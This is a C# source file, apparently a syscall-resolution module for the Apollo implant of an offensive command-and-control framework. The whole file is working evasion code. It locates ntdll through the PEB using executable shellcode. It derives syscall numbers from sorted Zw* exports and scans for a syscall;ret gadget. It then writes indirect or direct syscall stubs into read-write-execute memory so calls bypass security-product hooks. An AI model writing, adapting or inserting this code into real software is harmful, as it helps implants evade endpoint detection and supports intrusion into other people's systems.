using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.IO.MemoryMappedFiles;
using System.Linq;
using System.Runtime.InteropServices;
using ApolloInterop.Interfaces;
using DInvokeResolver.DInvoke.DynamicInvoke;

namespace SyscallService
{
    public unsafe class SyscallService : ISyscallResolver
    {
        private readonly Dictionary<string, uint> _syscallTable;
        private readonly ConcurrentDictionary<string, Delegate> _cache = new ConcurrentDictionary<string, Delegate>();
        private readonly bool _isAvailable;
        private readonly IntPtr _syscallRetGadget;

        // Indirect stub: 12 bytes
        // mov r10, rcx     ; 4C 8B D1
        // mov eax, <SSN>   ; B8 XX XX XX XX
        // jmp <rel32>      ; E9 XX XX XX XX  -> jumps to ntdll's syscall;ret gadget
        private static readonly byte[] IndirectStubTemplate =
        {
            0x4C, 0x8B, 0xD1,               // mov r10, rcx
            0xB8, 0x00, 0x00, 0x00, 0x00,   // mov eax, <SSN>
            0xE9, 0x00, 0x00, 0x00, 0x00    // jmp <rel32>
        };

        // Direct stub fallback: 11 bytes (if gadget not found)
        private static readonly byte[] DirectStubTemplate =
        {
            0x4C, 0x8B, 0xD1,               // mov r10, rcx
            0xB8, 0x00, 0x00, 0x00, 0x00,   // mov eax, <SSN>
            0x0F, 0x05,                      // syscall
            0xC3                             // ret
        };

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

        // x64 shellcode: mov rax, gs:[0x60]; ret — reads PEB pointer directly from TEB
        private static readonly byte[] _readPebStub = { 0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, 0xC3 };

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate IntPtr ReadPebDelegate();

        private static IntPtr ReadPeb()
        {
            IntPtr pStub = Marshal.AllocHGlobal(_readPebStub.Length);
            Marshal.Copy(_readPebStub, 0, pStub, _readPebStub.Length);
            uint oldProtect;
            VirtualProtect(pStub, (UIntPtr)_readPebStub.Length, 0x40 /* PAGE_EXECUTE_READWRITE */, out oldProtect);
            var func = (ReadPebDelegate)Marshal.GetDelegateForFunctionPointer(pStub, typeof(ReadPebDelegate));
            IntPtr pPeb = func();
            Marshal.FreeHGlobal(pStub);
            return pPeb;
        }

        public bool IsAvailable => _isAvailable;

        public SyscallService(IWin32ApiResolver resolver)
        {
            _isAvailable = IntPtr.Size == 8;
            if (!_isAvailable)
            {
                _syscallTable = new Dictionary<string, uint>();
                _syscallRetGadget = IntPtr.Zero;
                return;
            }

            // Get ntdll base via PEB bootstrap (same as Generic.cs)
            IntPtr ntdllBase = BootstrapGetNtdllBase();
            if (ntdllBase == IntPtr.Zero)
            {
                _isAvailable = false;
                _syscallTable = new Dictionary<string, uint>();
                _syscallRetGadget = IntPtr.Zero;
                return;
            }

            // Build syscall table from Zw* exports
            _syscallTable = BuildSyscallTable(ntdllBase);

            // Find syscall;ret gadget in ntdll .text section for indirect syscall
            _syscallRetGadget = FindSyscallRetGadget(ntdllBase);
        }

        private static IntPtr BootstrapGetNtdllBase()
        {
            IntPtr pPeb = ReadPeb();
            IntPtr pLdr = Marshal.ReadIntPtr(pPeb, 0x18);
            IntPtr pListHead = (IntPtr)((long)pLdr + 0x10);
            IntPtr pFlink = Marshal.ReadIntPtr(pListHead);

            IntPtr pCurrent = pFlink;
            while (pCurrent != pListHead)
            {
                // Read InLoadOrderLinks.Flink
                IntPtr nextFlink = Marshal.ReadIntPtr(pCurrent);
                // DllBase is at offset 0x30 in LDR_DATA_TABLE_ENTRY (after 3 LIST_ENTRYs = 6 pointers = 48 bytes)
                IntPtr dllBase = Marshal.ReadIntPtr(pCurrent, 0x30);
                // FullDllName UNICODE_STRING starts at offset 0x48
                IntPtr fullDllNameBuffer = Marshal.ReadIntPtr(pCurrent, 0x48 + IntPtr.Size); // skip Length+MaxLength (4 bytes, padded to 8)
                // On x64, UNICODE_STRING is 16 bytes (2+2+4padding+8 buffer ptr)
                // Actually: offset 0x48 = FullDllName.Length (ushort), 0x4A = MaxLen, 0x50 = Buffer
                IntPtr bufPtr = Marshal.ReadIntPtr(pCurrent, 0x50);

                if (dllBase != IntPtr.Zero && bufPtr != IntPtr.Zero)
                {
                    string dllName = Marshal.PtrToStringUni(bufPtr);
                    if (dllName != null && dllName.EndsWith("ntdll.dll", StringComparison.OrdinalIgnoreCase))
                    {
                        return dllBase;
                    }
                }
                pCurrent = nextFlink;
            }
            return IntPtr.Zero;
        }

        private static Dictionary<string, uint> BuildSyscallTable(IntPtr ntdllBase)
        {
            byte* lpNtdll = (byte*)ntdllBase;
            // Parse PE headers
            int e_lfanew = Marshal.ReadInt32(ntdllBase, 0x3C);
            // Optional header at e_lfanew + 0x18
            IntPtr optHeader = (IntPtr)(lpNtdll + e_lfanew + 0x18);
            // Export directory RVA at optHeader + 0x70 (x64)
            int exportRva = Marshal.ReadInt32((IntPtr)(lpNtdll + e_lfanew + 0x18 + 0x70));

            int numberOfNames = Marshal.ReadInt32((IntPtr)(lpNtdll + exportRva + 0x18));
            int addressOfFunctions = Marshal.ReadInt32((IntPtr)(lpNtdll + exportRva + 0x1C));
            int addressOfNames = Marshal.ReadInt32((IntPtr)(lpNtdll + exportRva + 0x20));
            int addressOfOrdinals = Marshal.ReadInt32((IntPtr)(lpNtdll + exportRva + 0x24));

            uint* names = (uint*)(lpNtdll + addressOfNames);
            uint* functions = (uint*)(lpNtdll + addressOfFunctions);
            ushort* ordinals = (ushort*)(lpNtdll + addressOfOrdinals);

            var zwFunctions = new Dictionary<string, ulong>();

            for (int i = 0; i < numberOfNames; i++)
            {
                string name = Marshal.PtrToStringAnsi(new IntPtr(lpNtdll + names[i]));
                if (name == null || !name.StartsWith("Zw"))
                    continue;

                ulong fnAddr = (ulong)(lpNtdll + functions[ordinals[i]]);
                zwFunctions[name] = fnAddr;
            }

            // Sort by address to derive SSN ordering
            var sorted = zwFunctions
                .OrderBy(x => x.Value)
                .Select((kvp, idx) => new { Name = "Nt" + kvp.Key.Substring(2), SSN = (uint)idx });

            var table = new Dictionary<string, uint>();
            foreach (var entry in sorted)
            {
                table[entry.Name] = entry.SSN;
            }

            return table;
        }

        /// <summary>
        /// Scan ntdll .text section for a syscall;ret (0F 05 C3) gadget.
        /// </summary>
        private static IntPtr FindSyscallRetGadget(IntPtr ntdllBase)
        {
            try
            {
                var peMetaData = Generic.GetPeMetaData(ntdllBase);
                foreach (var section in peMetaData.Sections)
                {
                    string sectionName = new string(section.Name).TrimEnd('\0');
                    if (sectionName != ".text")
                        continue;

                    IntPtr textStart = (IntPtr)((long)ntdllBase + section.VirtualAddress);
                    uint textSize = section.VirtualSize;

                    // Scan for 0F 05 C3 (syscall; ret)
                    byte* pText = (byte*)textStart;
                    for (uint i = 0; i < textSize - 2; i++)
                    {
                        if (pText[i] == 0x0F && pText[i + 1] == 0x05 && pText[i + 2] == 0xC3)
                        {
                            return (IntPtr)(pText + i);
                        }
                    }
                }
            }
            catch
            {
                // Fallback to direct syscall if gadget scan fails
            }
            return IntPtr.Zero;
        }

        public T GetSyscall<T>(string ntFunctionName) where T : Delegate
        {
            if (!_isAvailable)
                throw new PlatformNotSupportedException("Syscalls are only available on x64.");

            string cacheKey = ntFunctionName + "_" + typeof(T).FullName;
            if (_cache.TryGetValue(cacheKey, out Delegate cached))
                return (T)cached;

            if (!_syscallTable.TryGetValue(ntFunctionName, out uint ssn))
                throw new MissingMethodException($"Syscall not found: {ntFunctionName}");

            byte[] stub;
            if (_syscallRetGadget != IntPtr.Zero)
            {
                // Indirect syscall: jmp to ntdll gadget
                stub = BuildIndirectStub(ssn);
            }
            else
            {
                // Direct syscall fallback
                stub = BuildDirectStub(ssn);
            }

            var mapName = Guid.NewGuid().ToString();
            var mapFile = MemoryMappedFile.CreateNew(mapName, stub.Length, MemoryMappedFileAccess.ReadWriteExecute);
            var mapView = mapFile.CreateViewAccessor(0, stub.Length, MemoryMappedFileAccess.ReadWriteExecute);

            mapView.WriteArray(0, stub, 0, stub.Length);
            byte* pStub = (byte*)IntPtr.Zero;
            mapView.SafeMemoryMappedViewHandle.AcquirePointer(ref pStub);

            // For indirect syscall, patch the jmp rel32 now that we know the stub address
            if (_syscallRetGadget != IntPtr.Zero)
            {
                IntPtr jmpInstrAddr = (IntPtr)(pStub + 8); // offset of E9 instruction
                long rel32 = (long)_syscallRetGadget - ((long)jmpInstrAddr + 5);

                // Validate rel32 fits in int32
                if (rel32 >= int.MinValue && rel32 <= int.MaxValue)
                {
                    byte[] rel32Bytes = BitConverter.GetBytes((int)rel32);
                    pStub[9] = rel32Bytes[0];
                    pStub[10] = rel32Bytes[1];
                    pStub[11] = rel32Bytes[2];
                    pStub[12] = rel32Bytes[3];
                }
                else
                {
                    // Fall back to direct syscall if address too far
                    byte[] directStub = BuildDirectStub(ssn);
                    for (int i = 0; i < directStub.Length; i++)
                        pStub[i] = directStub[i];
                }
            }

            T del = (T)Marshal.GetDelegateForFunctionPointer((IntPtr)pStub, typeof(T));
            _cache[cacheKey] = del;
            return del;
        }

        private static byte[] BuildIndirectStub(uint ssn)
        {
            byte[] stub = new byte[IndirectStubTemplate.Length];
            Buffer.BlockCopy(IndirectStubTemplate, 0, stub, 0, IndirectStubTemplate.Length);
            byte[] ssnBytes = BitConverter.GetBytes(ssn);
            Buffer.BlockCopy(ssnBytes, 0, stub, 4, 4);
            // rel32 placeholder at offset 9 will be patched after mapping
            return stub;
        }

        private static byte[] BuildDirectStub(uint ssn)
        {
            byte[] stub = new byte[DirectStubTemplate.Length];
            Buffer.BlockCopy(DirectStubTemplate, 0, stub, 0, DirectStubTemplate.Length);
            byte[] ssnBytes = BitConverter.GetBytes(ssn);
            Buffer.BlockCopy(ssnBytes, 0, stub, 4, 4);
            return stub;
        }
    }
}
